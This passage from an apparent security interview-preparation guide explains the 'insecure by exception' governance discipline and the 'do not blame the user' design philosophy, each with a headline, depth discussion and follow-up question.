**Depth:** The default posture should be the safe one: deny by default, encryption on, least privilege, ports closed, MAC enforcing. When a genuine business need requires relaxing a control, that becomes an explicit *exception* — reviewed, time-boxed, owned, logged, and revisited — rather than the norm. This flips the economics: insecurity requires justification and leaves an audit trail, so the path of least resistance is the secure one. Contrast with the failure mode where everything is open and each protection must be argued for individually (security theatre that never gets prioritized). It pairs with "secure defaults": the framework/platform ships safe, and developers must consciously opt out, making the safe choice the default choice.

**Follow-up trap:** *"How is this different from just 'secure by default'?"* Secure-by-default is the *starting posture*; insecure-by-exception is the *governance discipline* around deviations — it insists that every deviation is tracked as a first-class, justified, expiring exception rather than silent drift. Together they ensure the system doesn't erode from a thousand undocumented "temporary" relaxations.

## Explain the "do not blame the user" philosophy.

**Headline:** When users make security mistakes, treat it as a design failure to be fixed, not user stupidity to be scolded — because blaming users doesn't change behaviour, but better design does.

**Depth:** Humans are part of the system; if a system is easy to use insecurely (confusing dialogs, no secure default, password rules that force reuse, phishable auth), users will predictably err, and "user education" is a weak, non-scalable control. The productive response is to remove the footgun: secure defaults, make the safe path the easy path, design UIs that make dangerous actions hard and clear, replace phishable passwords with phishing-resistant hardware/WebAuthn, and provide guardrails (undo, confirmation on truly destructive acts). This mirrors safety engineering ("do not blame the operator" → design fail-safe systems). Blaming users also suppresses reporting — people who fear blame hide mistakes, delaying incident response; a blameless culture surfaces problems early.

**Follow-up trap:** *"Does 'don't blame the user' mean users bear no responsibility?"* It's about *causation and remedy*, not absolution — the point is that fixing the *system* prevents the next thousand mistakes, whereas blaming one user prevents none. You still hold malicious insiders accountable; you just don't treat predictable human error as the root cause when the real fix is design.
